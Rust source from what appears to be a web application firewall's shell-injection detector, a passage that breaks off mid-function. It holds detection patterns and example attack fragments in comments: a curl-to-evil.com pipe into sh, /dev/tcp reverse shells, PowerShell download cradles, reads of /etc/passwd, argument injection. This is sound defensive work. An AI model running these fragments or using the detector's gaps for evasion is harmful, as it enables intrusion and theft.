//! The judgement of one parsed command, and the checks made beside it.

use super::commands::{
    arg_is_ciphertext_noise, has_plausible_shell_arg, has_script_ext_ci, is_dangerous_command,
    is_dup_source, is_glob_bin_path, is_net_device, is_probe_command, is_secondary_command,
    is_sensitive_file_target, is_sensitive_target, is_shell_interpreter, is_windows_command,
    needs_operands, requires_args_or_redir, split_command_path,
};
use super::lexer::{RedirKind, SepKind, Word};
use super::parser::{CmdRelation, CommandNode};
use super::{posix, update_best};
use crate::profile::{contains_ci, find_ci, has_local_telemetry_noise};
use crate::{Finding, Tier};

/// Detect Markdown inline backtick code surrounded by natural-language prose
/// (e.g. ``Run `rm -rf node_modules && npm install` and try again.``), so
/// tutorial/ticket text is demoted from `High` to `Medium` (#166).
fn is_markdown_prose_backtick(slice: &[u8]) -> bool {
    let Some(open) = slice.iter().position(|&b| b == b'`') else {
        return false;
    };
    let Some(close) = slice.iter().rposition(|&b| b == b'`') else {
        return false;
    };
    if close <= open {
        return false;
    }
    let before = &slice[..open];
    let after = &slice[close + 1..];
    // Real command injection uses a shell separator outside the backticks or glues directly without spaces.
    if before.last().is_some_and(|&b| !b.is_ascii_whitespace()) {
        return false;
    }
    let outer_has_sep = before
        .iter()
        .chain(after.iter())
        .any(|&b| matches!(b, b';' | b'|' | b'&' | b'$' | b'>' | b'<'));
    if outer_has_sep {
        return false;
    }
    let count_alpha_words = |seg: &[u8]| -> usize {
        seg.split(|&b| b.is_ascii_whitespace())
            .filter(|w| {
                let mut s = *w;
                while let Some(&first) = s.first()
                    && matches!(first, b'.' | b',' | b':' | b'?' | b'!')
                {
                    s = &s[1..];
                }
                while let Some(&last) = s.last()
                    && matches!(last, b'.' | b',' | b':' | b'?' | b'!')
                {
                    s = &s[..s.len() - 1];
                }
                s.len() >= 2 && s.iter().all(u8::is_ascii_alphabetic)
            })
            .count()
    };
    let before_words = count_alpha_words(before);
    let after_words = count_alpha_words(after);
    (before_words >= 1 && after_words >= 2) || before_words >= 3
}

/// Detect CLI argument injection flags that execute code or write/exfiltrate
/// sensitive files without needing a shell command separator (#163):
/// `-oProxyCommand=...`, `--checkpoint-action=exec=...`, `--output=/etc/...`,
/// `--post-file=/etc/...`, `find -exec <cmd> ;`.
pub(super) fn check_argument_injection(slice: &[u8], best: &mut Option<Finding>) {
    if contains_ci(slice, b"proxycommand=")
        || contains_ci(slice, b"--checkpoint-action=exec=")
        || contains_ci(slice, b"--checkpoint-action=exec ")
    {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.argument_injection",
                context: "arg_injection",
                span: 0..slice.len().min(128),
            },
        );
        return;
    }
    for flag in [
        b"--output=".as_slice(),
        b"--post-file=",
        b"--upload-file=",
        b"--config=",
    ] {
        if let Some(pos) = find_ci(slice, flag) {
            let target = &slice[pos + flag.len()..];
            if is_sensitive_file_target(target)
                || target.starts_with(b"/etc/")
                || target.starts_with(b"/var/www/")
                || target.starts_with(b"/root/")
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.argument_injection",
                        context: "arg_injection",
                        span: pos..slice.len().min(pos + 128),
                    },
                );
                return;
            }
        }
    }
    // `find ... -exec <cmd> ;` / `-exec <cmd> \;`
    if let Some(pos) = find_ci(slice, b"-exec ")
        && (pos == 0 || slice[pos - 1].is_ascii_whitespace())
    {
        let after = slice[pos + 6..].trim_ascii_start();
        let cmd_end = after
            .iter()
            .position(|&b| b.is_ascii_whitespace() || b == b';')
            .unwrap_or(after.len());
        let cmd = &after[..cmd_end];
        let has_term = after.contains(&b';') || contains_ci(after, b"\\;");
        if has_term && (is_dangerous_command(cmd) || is_secondary_command(cmd)) {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.argument_injection",
                    context: "arg_injection",
                    span: pos..slice.len().min(pos + 128),
                },
            );
        }
    }
}

/// Check obfuscated PowerShell cradles:
/// - Call-operator concatenation: `&('i'+'ex')`, `.('i'+'ex')`, `&("in"+"voke-expression")`
/// - Backtick-obfuscated `i`ex` / `p`o`w`e`r`s`h`e`l`l` with `-enc`/`-e`/`New-Object`/`DownloadString`
pub(super) fn check_powershell_obfuscated_cradle(slice: &[u8], best: &mut Option<Finding>) -> bool {
    // 1. Call-operator concat `&('i'+'ex')` or `.('i'+'ex')`.
    for open in wafi_common::find::byte_iter(b'(', slice) {
        if open > 0 && matches!(slice[open - 1], b'&' | b'.') {
            let pos = open - 1;
            let rest = &slice[pos + 2..slice.len().min(pos + 64)];
            if let Some(close) = rest.iter().position(|&c| c == b')') {
                let inner = &rest[..close];
                if inner.contains(&b'+') {
                    let folded: Vec<u8> = inner
                        .iter()
                        .copied()
                        .filter(|&c| c.is_ascii_alphabetic() || c == b'-')
                        .map(|c| c.to_ascii_lowercase())
                        .collect();
                    if matches!(
                        folded.as_slice(),
                        b"iex" | b"invoke-expression" | b"powershell" | b"cmd" | b"whoami" | b"net"
                    ) {
                        update_best(
                            best,
                            Finding {
                                tier: Tier::High,
                                construct: "shell.powershell",
                                context: "powershell_concat",
                                span: pos..(pos + 2 + close + 1),
                            },
                        );
                        return true;
                    }
                }
            }
        }
    }

    // 2. Backtick-obfuscated PowerShell (`p`o`w`e`r`s`h`e`l`l -enc ...`, `i`ex (new-object ...)`).
    // Always inspect a bounded head window (and tail when long) so padding past 2 KiB
    // cannot disable backtick-stripping.
    if slice.contains(&b'`') {
        let text = slice.trim_ascii();
        let windows: &[&[u8]] = if text.len() <= 4096 {
            &[text]
        } else {
            &[&text[..4096], &text[text.len() - 2048..]]
        };
        for win in windows {
            if !win
                .windows(2)
                .any(|w| w[0] == b'`' && w[1].is_ascii_alphabetic())
            {
                continue;
            }
            let stripped: Vec<u8> = win.iter().copied().filter(|&c| c != b'`').collect();
            let has_ps_cmd = contains_ci(&stripped, b"powershell")
                || contains_ci(&stripped, b"invoke-expression")
                || contains_ci(&stripped, b"iex ")
                || contains_ci(&stripped, b"iex(");
            let has_ps_payload = contains_ci(&stripped, b"-enc")
                || contains_ci(&stripped, b"-encodedcommand")
                || contains_ci(&stripped, b"downloadstring")
                || contains_ci(&stripped, b"net.webclient")
                || contains_ci(&stripped, b"new-object")
                || contains_ci(&stripped, b"invoke-webrequest")
                || contains_ci(&stripped, b"iwr ")
                || contains_ci(&stripped, b"http://")
                || contains_ci(&stripped, b"https://");
            if has_ps_cmd && has_ps_payload {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.powershell",
                        context: "powershell_backtick",
                        span: 0..slice.len(),
                    },
                );
                return true;
            }
        }
    }
    false
}

/// Check Server-Side Includes (`<!--#exec cmd="..."-->`).
pub(super) fn check_ssi_exec(input: &[u8], best: &mut Option<Finding>) {
    if let Some(pos) = find_ci(input, b"<!--#exec") {
        let rest = &input[pos + 9..];
        if contains_ci(rest, b"cmd=") || contains_ci(rest, b"cgi=") {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.ssi_exec",
                    context: "ssi",
                    span: pos..input.len(),
                },
            );
        }
    }
}

/// Check PowerShell download/execution cradles across the parsed command node.
fn check_powershell_node(node: &CommandNode, context: &'static str, best: &mut Option<Finding>) {
    let Some(cmd_word) = node.argv.first() else {
        return;
    };
    // The base name below is the end of the word: most end in none of these.
    const NAMES: [&[u8]; 6] = [
        b"powershell",
        b"powershell.exe",
        b"pwsh",
        b"pwsh.exe",
        b"iex",
        b"invoke-expression",
    ];
    if !NAMES.iter().any(|name| {
        cmd_word
            .norm
            .len()
            .checked_sub(name.len())
            .is_some_and(|at| cmd_word.norm[at..].eq_ignore_ascii_case(name))
    }) {
        return;
    }
    let (_, _, base) = split_command_path(&cmd_word.norm);
    if !matches!(base.len(), 3 | 4 | 8 | 10 | 14 | 17) {
        return;
    }
    let is_ps = base.eq_ignore_ascii_case(b"powershell")
        || base.eq_ignore_ascii_case(b"powershell.exe")
        || base.eq_ignore_ascii_case(b"pwsh")
        || base.eq_ignore_ascii_case(b"pwsh.exe");
    let is_iex = !is_ps
        && (base.eq_ignore_ascii_case(b"iex") || base.eq_ignore_ascii_case(b"invoke-expression"));

    if is_ps {
        let has_ps_flag = node.argv[1..].iter().any(|a| {
            let n: &[u8] = &a.norm;
            n.eq_ignore_ascii_case(b"-enc")
                || n.eq_ignore_ascii_case(b"-encodedcommand")
                || n.eq_ignore_ascii_case(b"-e")
                || n.eq_ignore_ascii_case(b"-ec")
                || n.eq_ignore_ascii_case(b"-c")
                || n.eq_ignore_ascii_case(b"-command")
                || n.eq_ignore_ascii_case(b"-nop")
                || n.eq_ignore_ascii_case(b"-noprofile")
                || n.eq_ignore_ascii_case(b"-w")
                || n.eq_ignore_ascii_case(b"-windowstyle")
                || n.eq_ignore_ascii_case(b"-exec")
                || n.eq_ignore_ascii_case(b"-executionpolicy")
                || contains_ci(n, b"downloadstring")
                || contains_ci(n, b"net.webclient")
                || contains_ci(n, b"iex")
        });
        if has_ps_flag || !matches!(node.relation, CmdRelation::Start) {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.powershell",
                    context,
                    span: node.span.clone(),
                },
            );
        }
        return;
    }

    if is_iex
        && node.argv.iter().any(|a| {
            contains_ci(&a.norm, b"webclient")
                || contains_ci(&a.norm, b"downloadstring")
                || contains_ci(&a.norm, b"new-object")
                || contains_ci(&a.norm, b"http://")
                || contains_ci(&a.norm, b"https://")
        })
    {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.powershell",
                context,
                span: node.span.clone(),
            },
        );
    }
}

/// Whether only blanks precede the command at `span` and it ends the value:
/// nothing but a separator or a comment follows it, or the value is short
/// (and no GraphQL `{` follows). Blanks around the value change neither.
fn is_leading_line_command(slice: &[u8], span: &std::ops::Range<usize>) -> bool {
    let blank_before = slice
        .get(..span.start)
        .is_some_and(|before| before.trim_ascii().is_empty());
    let rest = slice.get(span.end..).unwrap_or_default().trim_ascii_start();
    blank_before
        && (matches!(rest.first(), None | Some(b';' | b'|' | b'&' | b'#'))
            || (slice.trim_ascii().len() <= 32 && !slice.contains(&b'{')))
}

/// Whether the value ends with what is before `end`: only separators, blanks
/// or a comment follow.
fn ends_value(slice: &[u8], end: usize) -> bool {
    let rest = slice.get(end..).unwrap_or_default().trim_ascii_start();
    rest.first() == Some(&b'#')
        || rest
            .iter()
            .all(|&b| b.is_ascii_whitespace() || matches!(b, b';' | b'&' | b'|'))
}

/// Structurally judge one parsed [`CommandNode`].
pub(super) fn judge_command(
    node: &CommandNode<'_>,
    slice: &[u8],
    context: &'static str,
    posix_view: &mut Option<(posix::PosixView, posix::PosixView)>,
    best: &mut Option<Finding>,
) {
    // Whether `sh` would run this node at all (`posix.rs`): its line parses
    // and the node starts where a simple command can start. For a
    // redirection only the line must parse: it acts whichever word the
    // shell takes as the command. A command inside a group opened after a
    // word (`notes (rev 3)`) runs only in PowerShell (`posix_only`: not a
    // command PowerShell can run, so not at all).
    let mut posix_runs = |redirection: bool, posix_only: bool| {
        let (sh, zsh) =
            posix_view.get_or_insert_with(|| (posix::view(slice, false), posix::view(slice, true)));
        let start = node.span.start;
        if redirection {
            sh.parses_at(start) || zsh.parses_at(start)
        } else {
            [&*sh, &*zsh]
                .into_iter()
                .any(|v| v.runs_command_at(start) && !(posix_only && v.in_word_group(start)))
        }
    };

    // 1. Reverse shell redirection (`/dev/tcp/...`, `/dev/udp/...`) in redirects or args.
    for r in &node.redirects {
        if is_net_device(&r.target.norm) {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.redirection",
                    context,
                    span: node.span.clone(),
                },
            );
            return;
        }
    }
    if node.argv.iter().any(|a| is_net_device(&a.norm)) {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.redirection",
                context,
                span: node.span.clone(),
            },
        );
        return;
    }

    // 2. Dangerous POSIX environment-override injection (`LD_PRELOAD=... cmd`, `BASH_ENV=... sh`, `IFS=... cmd`).
    // POSIX environment variables are strictly uppercase and only execute when a command follows (`!node.argv.is_empty()`),
    // so ordinary URL query params like `&env=prod` never match.
    if !node.env_assigns.is_empty()
        && !node.argv.is_empty()
        && !matches!(node.relation, CmdRelation::Start)
    {
        let has_danger_env = node.env_assigns.iter().any(|(k, _)| {
            matches!(
                k.as_ref(),
                b"LD_PRELOAD" | b"LD_LIBRARY_PATH" | b"BASH_ENV" | b"ENV" | b"IFS"
            )
        });
        if has_danger_env {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.command_chain",
                    context,
                    span: node.span.clone(),
                },
            );
        }
    }

    // 3. PowerShell cradles.
    check_powershell_node(node, context, best);

    // 4. Redirection to/from sensitive local files even without a known command (`< /etc/passwd`, `> /var/www/x.php`).
    if !node.redirects.is_empty() {
        for r in &node.redirects {
            let is_leading_standalone = matches!(node.relation, CmdRelation::Start)
                && node.argv.is_empty()
                && slice
                    .get(..node.span.start)
                    .is_some_and(|before| before.trim_ascii().len() <= 2);
            let sensitive_file = is_sensitive_file_target(&r.target.norm);
            if (sensitive_file
                || (matches!(r.kind, RedirKind::Out | RedirKind::Append)
                    && (has_script_ext_ci(&r.target.norm, b".php")
                        || has_script_ext_ci(&r.target.norm, b".jsp")
                        || has_script_ext_ci(&r.target.norm, b".sh")
                        || r.target.norm.starts_with(b"/tmp/")
                        || r.target.norm.starts_with(b"/etc/"))))
                && (!matches!(node.relation, CmdRelation::Start)
                    || !node.argv.is_empty()
                    || (is_leading_standalone && r.target.norm.starts_with(b"/")))
                && (r.target.norm.contains(&b'\\') || posix_runs(true, false))
            {
                // Local noise may not drop this High verdict (#159).
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.redirection",
                        context,
                        span: node.span.clone(),
                    },
                );
            }
        }
    }

    let Some(cmd_word) = node.argv.first() else {
        return;
    };

    // Structural checks that the command would run at all (#159: these replace
    // noise exemptions, which an attacker can satisfy around a real payload):
    // - input redirected from a word that names no file (`id<YVw&`), or a
    //   redirection with no target at all (`(id<}&`, a syntax error), fails
    //   before the command starts;
    // - a `}` glued to a lone command word and followed by more word bytes
    //   (`zsh}fnS?gE`) does not end the word in POSIX sh, so the command name
    //   is the whole word, not `zsh`.
    // Keep the noisy-redirect veto scoped to single-word collisions and allow valid
    // shell path/expansion targets (`~/...`, `$var`, `${var:-/dev/null}`).
    if node.has_dangling_redirect
        || (node.argv.len() == 1
            && node.redirects.iter().any(|r| {
                matches!(r.kind, RedirKind::In) && {
                    let t: &[u8] = &r.target.norm;
                    let is_shell_expansion = t.starts_with(b"$") || t.starts_with(b"~/");
                    let has_path_char =
                        t.contains(&b'/') || t.contains(&b'\\') || t.contains(&b'.');
                    if is_shell_expansion {
                        false
                    } else {
                        !has_path_char
                            || t.iter().any(|&b| {
                                matches!(b, b'{' | b'}' | b'<' | b'>' | b'`' | b'^' | b'~')
                            })
                    }
                }
            }))
    {
        return;
    }
    if node.argv.len() == 1
        && node.redirects.is_empty()
        && slice.get(node.span.end) == Some(&b'}')
        && slice.get(node.span.end + 1).is_some_and(|&c| {
            !c.is_ascii_whitespace() && !matches!(c, b';' | b'|' | b'&' | b')' | b'`')
        })
    {
        return;
    }

    // 5. Glob-obfuscated binary path (`/???/??t`, `/bin/c?t`, `/usr/bin/w*ami`).
    if is_glob_bin_path(cmd_word)
        && (!matches!(node.relation, CmdRelation::Start)
            || !node.argv[1..].is_empty()
            || !node.redirects.is_empty())
    {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.command_chain",
                context,
                span: node.span.clone(),
            },
        );
        return;
    }

    let (is_abs_bin, is_rel_bin, base_raw) = split_command_path(&cmd_word.norm);
    if base_raw.is_empty() || base_raw.len() > 24 {
        return;
    }
    let mut cmd_buf = [0u8; 24];
    for (dst, &src) in cmd_buf.iter_mut().zip(base_raw.iter()) {
        *dst = src.to_ascii_lowercase();
    }
    let cmd = &cmd_buf[..base_raw.len()];

    let primary = is_dangerous_command(cmd);
    // `df` only as a chained command: a backticked `df` in a text is no attack.
    let secondary = is_secondary_command(cmd)
        || (cmd == b"df" && matches!(node.relation, CmdRelation::Chained(_)));
    if !primary && !secondary {
        return;
    }

    // Arguments that are random high-entropy ciphertext (Akamai `sensor_data`
    // `w>ATPC2h7L<`) are not evidence. They are ignored rather than vetoing the
    // command, so appending one to `; curl evil.com|sh` cannot hide it (#159).
    let clean_args: Vec<Word<'_>>;
    let args: &[Word<'_>] = if node.argv[1..]
        .iter()
        .any(|a| arg_is_ciphertext_noise(&a.norm))
    {
        clean_args = node.argv[1..]
            .iter()
            .filter(|a| !arg_is_ciphertext_noise(&a.norm))
            .cloned()
            .collect();
        &clean_args
    } else {
        &node.argv[1..]
    };
    let has_valid_redir = node.redirects.iter().any(|r| {
        let t: &[u8] = &r.target.norm;
        let is_plausible_target = !t.is_empty()
            && !arg_is_ciphertext_noise(t)
            && !t
                .iter()
                .any(|&b| matches!(b, b'?' | b'^' | b'*' | b'<' | b'>' | b'!' | b'~' | b'`'));
        // Input redirection `<target` must name a path or file with `/`, `\`, or `.`
        // (eliminates telemetry noise like `sh<YW^oya` or `SC<VkChIoXqHh`).
        if matches!(r.kind, RedirKind::In) {
            is_plausible_target && (t.contains(&b'/') || t.contains(&b'\\') || t.contains(&b'.'))
        } else if matches!(r.kind, RedirKind::DupIn) {
            is_dup_source(t)
        } else {
            is_plausible_target
        }
    });

    // POSIX commands are strictly lowercase (unless Windows command like CMD.EXE / PowerShell / WHOAMI).
    // This eliminates mixed-case random token collisions (`;ID`, `|Sh`, `;Cat`).
    if !is_windows_command(cmd) && base_raw.iter().any(u8::is_ascii_uppercase) {
        return;
    }

    // In bare Start context, never flag a whole-quoted literal string (`"cat"`, `'id'`).
    if matches!(node.relation, CmdRelation::Start) && cmd_word.whole_quoted {
        return;
    }

    // A POSIX command must be one `sh` would run. cmd.exe and PowerShell
    // commands are read by other grammars (`;` is no separator there, `^`
    // escapes), so this does not apply to them.
    if !is_windows_command(cmd) && !posix_runs(false, posix::is_posix_only(cmd)) {
        return;
    }
    // More reasons the command never does anything, from how it runs:
    // - an output redirection to a directory (`tr>.`, `id>x/`) fails before
    //   the command starts;
    // - a shell or script interpreter with no arguments reads a script from
    //   its standard input, so with no pipe or input redirection into it
    //   (`cmd>D[`, `sh>out`) it reads the application's empty input;
    // - a utility that needs operands (`cp`, `tr`, `curl`) fails without
    //   them, whatever its output redirection (`mv>6z`);
    // - `reg` and `make` do nothing dangerous without a subcommand
    //   (`reg query HKLM\...`) or option (`make -f`, `make --eval=`): `make
    //   it manually` is prose.
    if node.redirects.iter().any(|r| {
        let t: &[u8] = &r.target.norm;
        matches!(r.kind, RedirKind::Out | RedirKind::Append)
            && (t == b"." || t == b".." || t.ends_with(b"/") || t.ends_with(b"\\"))
    }) {
        return;
    }
    if node.argv.len() == 1
        && (is_shell_interpreter(cmd)
            || matches!(
                cmd,
                b"python" | b"python2" | b"python3" | b"perl" | b"ruby" | b"php" | b"node" | b"lua"
            ))
        && node.relation != CmdRelation::Chained(SepKind::Pipe)
        && !node.redirects.iter().any(|r| {
            matches!(
                r.kind,
                RedirKind::In | RedirKind::HereDoc | RedirKind::HereStr | RedirKind::ReadWrite
            )
        })
    {
        return;
    }
    if matches!(cmd, b"reg" | b"reg.exe")
        && !node.argv.get(1).is_some_and(|a| {
            const SUBCOMMANDS: [&[u8]; 12] = [
                b"query", b"add", b"delete", b"copy", b"save", b"restore", b"load", b"unload",
                b"compare", b"export", b"import", b"flags",
            ];
            SUBCOMMANDS.iter().any(|s| a.norm.eq_ignore_ascii_case(s))
        })
    {
        return;
    }
    if node.argv.len() == 1
        && needs_operands(cmd)
        && !node.redirects.iter().any(|r| {
            matches!(
                r.kind,
                RedirKind::In | RedirKind::HereDoc | RedirKind::HereStr | RedirKind::ReadWrite
            )
        })
    {
        return;
    }
    if cmd == b"make"
        && !node.argv[1..]
            .iter()
            .any(|a| a.norm.starts_with(b"-") || a.norm.contains(&b'/'))
    {
        return;
    }

    // A command span that is itself telemetry noise is demoted (#159).
    let local_noise = has_local_telemetry_noise(slice, node.span.clone());

    let has_args = !args.is_empty();
    let has_redir = has_valid_redir;
    // `git` is only high-risk with dangerous exfil/exec subcommands or URLs (`clone`, `-c`, `ext::`, `http://`),
    // avoiding developer prose like `git commit -m "fix" && git push` (#166).
    if cmd == b"git" {
        let git_danger = args.iter().any(|a| {
            let n: &[u8] = &a.norm;
            n.eq_ignore_ascii_case(b"clone")
                || n.eq_ignore_ascii_case(b"-c")
                || n.eq_ignore_ascii_case(b"upload-pack")
                || n.eq_ignore_ascii_case(b"daemon")
                || contains_ci(n, b"http://")
                || contains_ci(n, b"https://")
                || contains_ci(n, b"ssh://")
                || contains_ci(n, b"ext::")
                || contains_ci(n, b"sshcommand")
        });
        if !git_danger {
            return;
        }
    }
    // PowerShell `iwr`/`irm` (3-letter aliases) require an explicit URL or PowerShell flag (`-uri`, `-outfile`, etc.).
    if matches!(cmd, b"iwr" | b"irm") {
        let ps_net_arg = args.iter().any(|a| {
            let n: &[u8] = &a.norm;
            contains_ci(n, b"http://")
                || contains_ci(n, b"https://")
                || n.eq_ignore_ascii_case(b"-uri")
                || n.eq_ignore_ascii_case(b"-outfile")
                || n.eq_ignore_ascii_case(b"-usebasicparsing")
        });
        if !ps_net_arg {
            return;
        }
    }
    // Azure CLI `az` (2-letter command) requires a real `az` subcommand (`login`, `account`, `ad`, `vm`, `keyvault`, `storage`, `aks`, `rest`, `role`, `group`).
    if cmd == b"az" {
        let az_sub = args.first().is_some_and(|a| {
            matches!(
                a.norm.as_ref(),
                b"login"
                    | b"account"
                    | b"ad"
                    | b"vm"
                    | b"keyvault"
                    | b"storage"
                    | b"aks"
                    | b"rest"
                    | b"role"
                    | b"group"
                    | b"network"
                    | b"webapp"
            )
        });
        if !az_sub {
            return;
        }
    }
    // 2-letter `sc`/`cc`/`vi` commands require a plausible flag/subcommand/file arg (eliminates `sc 4f`, `cc>&-{oy70}`).
    if matches!(cmd, b"sc" | b"cc" | b"vi") {
        let valid_2letter = match cmd {
            b"sc" => args.first().is_some_and(|a| {
                a.norm.eq_ignore_ascii_case(b"create")
                    || a.norm.eq_ignore_ascii_case(b"config")
                    || a.norm.eq_ignore_ascii_case(b"start")
                    || a.norm.eq_ignore_ascii_case(b"stop")
                    || a.norm.eq_ignore_ascii_case(b"delete")
                    || a.norm.eq_ignore_ascii_case(b"query")
                    || a.norm.eq_ignore_ascii_case(b"binpath=")
            }),
            _ => args.iter().any(|a| {
                let n: &[u8] = &a.norm;
                n.starts_with(b"-") || n.contains(&b'/') || n.contains(&b'.')
            }),
        };
        if !valid_2letter {
            return;
        }
    }
    // Single-letter `w` command collides heavily with random telemetry tokens (`w rvhrV`, `w>abc`);
    // require clean Unix flags (`-h`/`-s`/`-f`/`-u`) or redirection to an absolute/sensitive path.
    if cmd == b"w" {
        let w_valid = !local_noise
            && (args
                .first()
                .is_some_and(|a| a.norm.starts_with(b"-") && a.norm.len() <= 4)
                || node.redirects.iter().any(|r| {
                    r.target.norm.starts_with(b"/") || is_sensitive_file_target(&r.target.norm)
                }));
        if !w_valid {
            return;
        }
    }
    let has_sensitive_arg = args.iter().any(|a| is_sensitive_target(&a.norm));
    let has_plausible_arg = has_plausible_shell_arg(args);
    let has_shell_exec_flag = is_shell_interpreter(cmd)
        && args.iter().any(|a| {
            a.norm.eq_ignore_ascii_case(b"-c")
                || a.norm.eq_ignore_ascii_case(b"/c")
                || a.norm.eq_ignore_ascii_case(b"/k")
                || a.norm.eq_ignore_ascii_case(b"-i")
        });

    match node.relation {
        CmdRelation::Subshell { backtick } => {
            if !has_args && !has_redir && requires_args_or_redir(cmd) {
                return;
            }
            let mut tier = if primary || has_args || has_redir || cmd == b"id" || is_abs_bin {
                Tier::High
            } else {
                Tier::Medium
            };
            // #166: demote Markdown inline backtick commands embedded inside natural-language prose.
            if backtick && tier == Tier::High && is_markdown_prose_backtick(slice) {
                tier = Tier::Medium;
            }
            // Noise may demote Medium to Low, never drop High (#159).
            if local_noise && tier == Tier::Medium && !is_abs_bin && !has_sensitive_arg {
                tier = Tier::Low;
            }
            update_best(
                best,
                Finding {
                    tier,
                    construct: "shell.command_substitution",
                    context: "subshell",
                    span: node.span.clone(),
                },
            );
        }

        CmdRelation::BraceExpanded => {
            // `{cat,/etc/passwd}`, `{id}`, `{curl,http://...}`
            if !has_args && !has_redir && requires_args_or_redir(cmd) {
                return;
            }
            let mut tier = if primary || has_plausible_arg || has_redir || has_sensitive_arg {
                Tier::High
            } else {
                Tier::Medium
            };
            if local_noise && tier == Tier::Medium && !is_abs_bin && !has_sensitive_arg {
                tier = Tier::Low;
            }
            update_best(
                best,
                Finding {
                    tier,
                    construct: "shell.command_chain",
                    context: "brace",
                    span: node.span.clone(),
                },
            );
        }

        CmdRelation::Chained(sep) => {
            let ends_as_probe = is_probe_command(cmd) && ends_value(slice, node.span.end);
            // Single `&` is very common in URL query strings (`a=1&id=2`); require
            // clean args/redir, absolute path, obfuscation, a trailing separator
            // (`&whoami&`) or a probe that ends the value (`x&id`, #194).
            if sep == SepKind::Amp
                && !is_abs_bin
                && !has_args
                && !has_redir
                && !ends_as_probe
                && !cmd_word.obfuscated
                && !(node.has_trailing_sep && matches!(cmd, b"whoami" | b"uname" | b"id"))
            {
                return;
            }
            // In chained context, reject unclosed quote noise unless we have high-confidence proof.
            if node.has_unclosed_quote && !has_sensitive_arg && !is_abs_bin && !has_shell_exec_flag
            {
                return;
            }
            // Allow standalone `;ls`, `|ls`, `;dir` (zero-arg recon listing after explicit `;`/`|`/`&&`/`||`).
            let bare_dir_listing = !has_args
                && !has_redir
                && matches!(cmd, b"ls" | b"dir")
                && matches!(
                    sep,
                    SepKind::Semi | SepKind::Pipe | SepKind::And | SepKind::Or
                );
            if bare_dir_listing {
                update_best(
                    best,
                    Finding {
                        tier: if local_noise { Tier::Low } else { Tier::Medium },
                        construct: "shell.command_fragment",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // A probe that ends the value (#194): after `&` or a line break, or
            // touching its separator (`;ps`, `|df`).
            let touches_separator = node
                .span
                .start
                .checked_sub(1)
                .is_some_and(|i| matches!(slice[i], b';' | b'|' | b'&'));
            let probe_at_end = ends_as_probe
                && (matches!(sep, SepKind::Amp | SepKind::Newline) || touches_separator);
            if !has_args
                && !has_redir
                && requires_args_or_redir(cmd)
                && !probe_at_end
                && !is_abs_bin
                && !is_rel_bin
            {
                return;
            }
            // Ambiguous secondary commands (`echo`, `sleep`, `dir`, `find`, `type`, `net`, `set`, `id`)
            // in chained context:
            if secondary && !primary {
                if !has_args && !has_redir && !is_abs_bin && !is_rel_bin {
                    // `; id`, `| id`, `&& id` and the like anywhere, leading
                    // `\nid` (`%0aid`) with no GraphQL `{` context, and probes
                    // that end the value.
                    let anywhere = sep != SepKind::Newline
                        && matches!(
                            cmd,
                            b"id" | b"pwd" | b"hostname" | b"ifconfig" | b"ipconfig"
                        );
                    let leading_newline_id = sep == SepKind::Newline
                        && cmd == b"id"
                        && is_leading_line_command(slice, &node.span);
                    if anywhere || leading_newline_id || probe_at_end {
                        let (mut tier, construct) = if cmd_word.obfuscated {
                            (Tier::High, "shell.command_chain")
                        } else {
                            (Tier::Medium, "shell.command_fragment")
                        };
                        if local_noise && tier == Tier::Medium {
                            tier = Tier::Low;
                        }
                        update_best(
                            best,
                            Finding {
                                tier,
                                construct,
                                context,
                                span: node.span.clone(),
                            },
                        );
                    }
                    return;
                }
                if is_rel_bin && !has_args && !has_redir {
                    update_best(
                        best,
                        Finding {
                            tier: if local_noise { Tier::Low } else { Tier::Medium },
                            construct: "shell.command_fragment",
                            context,
                            span: node.span.clone(),
                        },
                    );
                    return;
                }
                // `echo`/`printf` with no redirection only print: a probe
                // (`;echo $x`), not a change (#166).
                if matches!(cmd, b"echo" | b"printf") && !has_redir && !has_sensitive_arg {
                    update_best(
                        best,
                        Finding {
                            tier: if local_noise { Tier::Low } else { Tier::Medium },
                            construct: "shell.command_fragment",
                            context,
                            span: node.span.clone(),
                        },
                    );
                    return;
                }
                // `; sleep 10`, `| dir c:/`, `; ls -la`, `& net user a b /add`, `; echo test > /tmp/x`
                let is_win_net_subcmd = cmd == b"net"
                    && args.first().is_some_and(|a| {
                        a.norm.eq_ignore_ascii_case(b"user")
                            || a.norm.eq_ignore_ascii_case(b"localgroup")
                            || a.norm.eq_ignore_ascii_case(b"group")
                            || a.norm.eq_ignore_ascii_case(b"share")
                            || a.norm.eq_ignore_ascii_case(b"use")
                    });
                if is_abs_bin
                    || has_plausible_arg
                    || has_redir
                    || has_sensitive_arg
                    || is_win_net_subcmd
                {
                    update_best(
                        best,
                        Finding {
                            tier: Tier::High,
                            construct: "shell.command_chain",
                            context,
                            span: node.span.clone(),
                        },
                    );
                }
                return;
            }

            // Primary dangerous command in chained context.
            if is_rel_bin && !has_args && !has_redir {
                update_best(
                    best,
                    Finding {
                        tier: if local_noise { Tier::Low } else { Tier::Medium },
                        construct: "shell.command_fragment",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            if !has_args && !has_redir && !is_abs_bin && !cmd_word.obfuscated {
                if matches!(cmd, b"whoami" | b"uname") {
                    update_best(
                        best,
                        Finding {
                            tier: Tier::High,
                            construct: "shell.command_chain",
                            context,
                            span: node.span.clone(),
                        },
                    );
                }
                return;
            }
            if sep == SepKind::Newline
                && !is_abs_bin
                && !cmd_word.obfuscated
                && !has_plausible_arg
                && !has_redir
                && !has_sensitive_arg
                && !has_shell_exec_flag
            {
                return;
            }
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.command_chain",
                    context,
                    span: node.span.clone(),
                },
            );
        }

        CmdRelation::Grouped => {
